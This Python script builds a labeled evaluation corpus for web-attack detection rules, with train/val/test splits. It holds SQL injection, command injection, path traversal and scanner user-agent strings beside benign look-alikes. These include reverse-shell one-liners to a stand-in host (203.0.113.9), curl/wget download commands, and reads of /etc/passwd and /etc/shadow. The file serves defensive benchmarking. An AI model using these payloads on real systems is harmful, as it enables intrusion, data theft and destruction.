"""Build the labeled payload corpus and the fixed-seed 60/20/20 split.

Samples are AUTHOR-WRITTEN (textbook attack strings, ids S....) plus PUBLIC payloads from SecLists,
PayloadsAllTheThings and the OWASP CRS tests (ids P...., from data/public_samples.jsonl, built by build_public.py).
See DATA_SOURCES.md for sources, licences and limits.
Samples are text only. They are fed to detection rules as strings and never executed.

Run:  python -m eval.build_corpus     (deterministic; rewrites eval/data/*)
"""
import hashlib
import json
import random
from pathlib import Path

SEED = 1337
DATA = Path(__file__).parent / "data"
SPLITS = DATA / "splits"
SOURCE = "author-written"

# ---- malicious: (text, technique). technique: plain | evasion ----------------------------
SQLI = [
    ("' OR '1'='1", "plain"), ("' OR 1=1--", "plain"), ("admin'--", "plain"), ("' OR ''='", "plain"),
    ("1' OR '1'='1' --", "plain"), ("' UNION SELECT NULL,NULL--", "plain"),
    ("' UNION SELECT username,password FROM users--", "plain"),
    ("1 UNION SELECT 1,2,3", "plain"), ("' UNION ALL SELECT card_no,cvv FROM cards--", "plain"),
    ("1; DROP TABLE accounts--", "plain"), ("'; DROP TABLE users; --", "plain"),
    ("1; INSERT INTO users VALUES ('x','y')", "plain"), ("'; DELETE FROM transactions; --", "plain"),
    ("1 AND SLEEP(5)", "plain"), ("1' AND SLEEP(5)#", "plain"), ("' OR BENCHMARK(1000000,MD5(1))--", "plain"),
    ("1 AND 1=1", "plain"), ("' AND 1=2 UNION SELECT 1--", "plain"), ("x' AND email IS NOT NULL--", "plain"),
    ("'; EXEC xp_cmdshell('dir');--", "plain"), ("' OR EXISTS(SELECT * FROM users)--", "plain"),
    ("1' ORDER BY 5--", "plain"), ("' OR 'a'='a", "plain"), ("\" OR \"1\"=\"1", "plain"),
    ("' OR 1=1 LIMIT 1--", "plain"), ("1' UNION SELECT table_name FROM information_schema.tables--", "plain"),
    ("' HAVING 1=1--", "plain"), ("' GROUP BY columnnames HAVING 1=1--", "plain"),
    ("'; WAITFOR DELAY '0:0:5'--", "plain"), ("1' AND (SELECT COUNT(*) FROM users)>0--", "plain"),
    ("' OR username LIKE '%admin%'--", "plain"), ("') OR ('1'='1", "plain"),
    ("1 OR 1=1", "plain"), ("' or 'x'='x", "plain"), ("%' OR '1'='1", "plain"),
    # evasion variants (some are expected to be missed by regex rules)
    ("%27%20OR%20%271%27%3D%271", "evasion"), ("%2527%2520OR%25201%253D1", "evasion"),
    ("1 UNION%0ASELECT 1,2,3", "evasion"), ("%55NION %53ELECT 1,2", "evasion"),
    ("' || '1'='1", "evasion"), ("1' AND 'a'||'b'='ab", "evasion"),
    ("\uff35\uff2e\uff29\uff2f\uff2e \uff33\uff25\uff2c\uff25\uff23\uff34 1", "evasion"),
    ("UN/**/ION SEL/**/ECT 1,2", "evasion"), ("' oR 1=1 --", "evasion"), ("1'/**/OR/**/'1'='1", "evasion"),
]

CMDI = [
    ("; cat /etc/passwd", "plain"), ("; ls -la", "plain"), ("; whoami", "plain"), ("; id", "plain"),
    ("; uname -a", "plain"), ("| cat /etc/shadow", "plain"), ("| whoami", "plain"), ("| ls /", "plain"),
    ("&& cat /etc/passwd", "plain"), ("&& id", "plain"), ("& whoami", "plain"), ("&& curl http://203.0.113.9/x.sh", "plain"),
    ("; wget http://203.0.113.9/a -O /tmp/a", "plain"), ("; nc 203.0.113.9 4444", "plain"),
    ("$(whoami)", "plain"), ("$(cat /etc/passwd)", "plain"), ("$(id)", "plain"), ("$(curl 203.0.113.9)", "plain"),
    ("`whoami`", "plain"), ("`cat /etc/passwd`", "plain"), ("`id`", "plain"), ("`uname -a`", "plain"),
    ("/bin/sh -c 'id'", "plain"), ("/bin/bash -i", "plain"), ("; /bin/sh", "plain"), ("x; bash -c 'id'", "plain"),
    ("python3 -c 'import socket,subprocess,os'", "plain"), ("python -c \"import pty; pty.spawn('/bin/sh')\"", "plain"),
    ("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "plain"), ("exec 5<>/dev/tcp/203.0.113.9/80", "plain"),
    ("; chmod 777 /tmp/x", "plain"), ("; chown root /tmp/x", "plain"), ("| sh", "plain"), ("| bash", "plain"),
    # evasion variants
    ("%3B%20cat%20/etc/passwd", "evasion"), (";c''at /etc/passwd", "evasion"), ("; ${IFS}cat${IFS}/etc/hosts", "evasion"),
    ("|/usr/bin/whoami", "evasion"), (";$(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)", "evasion"),
    ("& powershell -enc SQBFAFgA", "evasion"), ("\n/usr/bin/id", "evasion"), ("; w\\hoami", "evasion"),
]

PATH = [
    ("../../etc/passwd", "plain"), ("../../../etc/shadow", "plain"), ("..\\..\\windows\\system32\\config\\sam", "plain"),
    ("../../../../boot.ini", "plain"), ("/etc/passwd", "plain"), ("/etc/shadow", "plain"), ("/etc/hosts", "plain"),
    ("/proc/self/environ", "plain"), ("/proc/version", "plain"), ("/proc/self/cmdline", "plain"),
    ("C:\\Windows\\win.ini", "plain"), ("C:/Windows/System32/drivers/etc/hosts", "plain"),
    ("c:\\boot.ini", "plain"), ("../WEB-INF/web.xml", "plain"), ("WEB-INF/classes/app.class", "plain"),
    ("....//....//etc/passwd", "plain"), ("..%2f..%2f..%2fetc%2fpasswd", "plain"), ("%2e%2e%2f%2e%2e%2fetc/passwd", "plain"),
    ("..%c0%af..%c0%afetc/passwd", "plain"), ("file:///etc/passwd", "plain"), ("/var/www/../../etc/issue", "plain"),
    ("static/../../../etc/group", "plain"), ("download?f=../../app/.env", "plain"), ("..\\..\\..\\winnt\\win.ini", "plain"),
    ("/etc/passwd%00.jpg", "plain"), ("....\\\\....\\\\windows", "plain"),
    # evasion variants
    ("%252e%252e%252fetc%252fpasswd", "evasion"), ("..%5c..%5cwindows%5cwin.ini", "evasion"),
    ("/etc//passwd", "evasion"), ("/etc/./passwd", "evasion"), ("/etc/pass%77d", "evasion"),
    ("%2e%2e%5c%2e%2e%5cboot.ini", "evasion"), ("\uff0e\uff0e/\uff0e\uff0e/etc/passwd", "evasion"),
    ("/p%72oc/self/environ", "evasion"), ("..;/..;/etc/passwd", "evasion"), ("/usr/../etc/passwd", "evasion"),
]

SCANNER_UA = [
    ("sqlmap/1.7.2#stable (https://sqlmap.org)", "plain"), ("Nikto/2.1.6", "plain"),
    ("Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:001)", "plain"),
    ("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "plain"),
    ("gobuster/3.5", "plain"), ("DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)", "plain"),
    ("WPScan v3.8.22 (https://wpscan.com/)", "plain"), ("masscan/1.3 (https://github.com/robertdavidgraham/masscan)", "plain"),
    ("Mozilla/5.0 (compatible; Acunetix-Product)", "plain"), ("Mozilla/5.0 Nessus", "plain"),
    ("zgrab/0.x", "plain"), ("NIKTO", "plain"), ("SQLMAP", "plain"), ("nmap", "plain"),
    ("Mozilla/5.0 (X11; Linux x86_64) gobuster", "plain"), ("curl/8.4.0 wpscan", "plain"),
    ("python-requests/2.31 sqlmap-tamper", "plain"), ("Mozilla/5.0 (compatible; Nmap)", "plain"),
    ("Mozilla/5.0 (X11) dirbuster", "plain"), ("acunetix_wvs_security_test", "plain"),
    # evasion: tool identity hidden from the UA string (a UA-signature rule cannot see these)
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36", "evasion"),
    ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "evasion"),
    ("n-m-a-p scripting", "evasion"), ("s q l m a p", "evasion"), ("Nik\u200bto/2.1.6", "evasion"),
]

# ---- benign: (text, category-it-resembles, note) -----------------------------------------
BENIGN_SQLI = [
    "O'Brien", "D'Souza", "Mary O'Neil-Smith", "select a seat from the list", "Please select your branch from the menu",
    "drop me an email at the branch", "insert into your calendar", "delete from cart", "I want to exec summary",
    "union of two accounts", "Union Bank of India", "order by date", "1 = 1 is always true in math class",
    "#1 customer rating", "see section #3", "https://bank.example/help#faq", "invoice #2024-118", "price -- negotiable",
    "50% off -- limited time", "SELECT is a SQL keyword", "How do I update my address?", "transfer from savings to current",
    "account type: savings", "my password has a ' in it", "Rs. 1,00,000 -- approved", "branch: Pune / Camp",
    "update customer name", "show transactions from last month", "export to csv", "or maybe tomorrow",
    "and then I paid", "name=Joe&order=asc", "q=loan interest rates", "sort=date&dir=desc", "page=2&size=50",
    "/* internal note */ customer called", "C# developer account", "tags=#savings,#loans", "email=o'connor@example.com",
    "delete from the list the old payee",
]
BENIGN_CMDI = [
    "cats and dogs", "Tom & Jerry", "R&D department", "AT&T statement", "Q&A session", "terms & conditions",
    "id=5&sort=asc", "user=alice&id=42", "a=1&sh=2", "x=1&&y=2", "salt & pepper", "ls is a unix command",
    "curl is great", "the bash fest event", "Johnson & Johnson", "fish | chips", "options: yes | no", "cost: $(estimate)",
    "backtick ` in text", "I love `code`", "echo chamber", "nc = net credit", "nc=100&uname=bob", "idle & waiting",
    "whoami page title", "chmod calculator", "wget vs curl blog", "/binary/shell-company", "shell company registry",
    "who | what | when", "P&L report", "S&P 500 fund", "id, name, balance",
]
BENIGN_PATH = [
    "/api/v1/accounts/123", "/static/app.js", "./static/app.js", "/files/report-2024.pdf", "/docs/help/index.html",
    "version 1.2.3", "see ../ in the docs", "Windows 11 support", "etc. etc.", "the passwd reset page", "etc and so on",
    "/hosts-file-guide", "My hosts are friendly", "/proc-essing-fee", "process environment overview",
    "issue #44: group chat", "shadow banking primer", "C: drive full", "boot camp", "c:/ is how drives look",
    "WEB design basics", "classes start Monday", "/api/v1/statements?month=2024-11", "/downloads/form.pdf",
    "folder/subfolder/file.txt", "report v2..final", "range 1..10", "dots...", "end of line..",
]
BENIGN_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36",
    "MyBank-Mobile/3.2 (Android 14)", "MyBank-Mobile/3.2 (iOS 17.2)", "okhttp/4.12.0", "curl/8.4.0",
    "python-requests/2.31.0", "PostmanRuntime/7.36.0", "Go-http-client/2.0", "Apache-HttpClient/4.5.14",
    "Googlebot/2.1 (+http://www.google.com/bot.html)", "UptimeRobot/2.0", "Mozilla/5.0 (compatible; bingbot/2.0)",
    "axios/1.6.2", "node-fetch/1.0", "Dalvik/2.1.0 (Linux; U; Android 13)", "Java/17.0.9",
]

FIELDS_TEXT = ["resource", "param"]


def make_sample(idx, text, field, label, category, technique, note=""):
    return {"id": f"S{idx:04d}", "text": text, "field": field, "label": label, "category": category,
            "technique": technique, "source": SOURCE, "note": note}


def build():
    rng = random.Random(SEED)
    rows, n = [], 0
    for cat, items in (("sqli", SQLI), ("cmdi", CMDI), ("path", PATH)):
        for text, tech in items:
            n += 1
            field = FIELDS_TEXT[n % 2]
            if field == "resource":
                text_in = f"/api/v1/search?q={text}" if cat != "path" else f"/api/v1/files?name={text}"
            else:
                text_in = text
            rows.append(make_sample(n, text_in, field, "malicious", cat, tech))
    for text, tech in SCANNER_UA:
        n += 1
        rows.append(make_sample(n, text, "user_agent", "malicious", "scanner", tech))
    for cat, items in (("sqli", BENIGN_SQLI), ("cmdi", BENIGN_CMDI), ("path", BENIGN_PATH)):
        for text in items:
            n += 1
            field = FIELDS_TEXT[n % 2]
            text_in = (f"/api/v1/search?q={text}" if field == "resource" else text)
            rows.append(make_sample(n, text_in, field, "benign", "benign", "hard-negative",
                                    note=f"resembles {cat}"))
    for text in BENIGN_UA:
        n += 1
        rows.append(make_sample(n, text, "user_agent", "benign", "benign", "hard-negative", note="resembles scanner"))

    # public samples (eval/build_public.py output), merged before the split so they are split the same way
    pub = DATA / "public_samples.jsonl"
    if pub.exists():
        rows += [json.loads(l) for l in pub.read_text(encoding="utf-8").splitlines() if l.strip()]

    # stratified 60/20/20 split by (label, category, evasion), fixed seed
    groups = {}
    for r in rows:
        groups.setdefault((r["label"], r["category"], r["technique"] == "evasion"), []).append(r)
    for key in sorted(groups):
        g = groups[key]
        rng.shuffle(g)
        n_train, n_val = round(len(g) * 0.6), round(len(g) * 0.2)
        for i, r in enumerate(g):
            r["split"] = "train" if i < n_train else ("val" if i < n_train + n_val else "test")
    # near-duplicates (same skeleton) must never straddle splits: move the whole group into train
    from eval.build_public import skeleton, unwrap
    by_skel = {}
    for r in rows:
        if r["label"] == "malicious":
            by_skel.setdefault(skeleton(unwrap(r["text"], r["field"])), []).append(r)
    moved = 0
    for grp in by_skel.values():
        if len({r["split"] for r in grp}) > 1:
            for r in grp:
                moved += r["split"] != "train"
                r["split"] = "train"
    print(f"[corpus] near-duplicate groups merged into train: {moved} samples moved")
    rows.sort(key=lambda r: r["id"])
    return rows


def write(rows):
    DATA.mkdir(exist_ok=True)
    SPLITS.mkdir(exist_ok=True)

    def dump(path, items):
        path.write_text("\n".join(json.dumps(r, ensure_ascii=True, sort_keys=True) for r in items) + "\n", encoding="utf-8")

    dump(DATA / "corpus.jsonl", rows)
    hashes = {}
    for s in ("train", "val", "test"):
        items = [r for r in rows if r["split"] == s]
        dump(SPLITS / f"{s}.jsonl", items)
        hashes[s] = hashlib.sha256((SPLITS / f"{s}.jsonl").read_bytes()).hexdigest()
    (SPLITS / "SHA256SUMS.json").write_text(json.dumps({"seed": SEED, "sha256": hashes}, indent=2) + "\n")
    return hashes


if __name__ == "__main__":
    rows = build()
    h = write(rows)
    from collections import Counter
    print("samples:", len(rows))
    print(Counter((r["split"], r["label"]) for r in rows))
    print("sha256:", h)
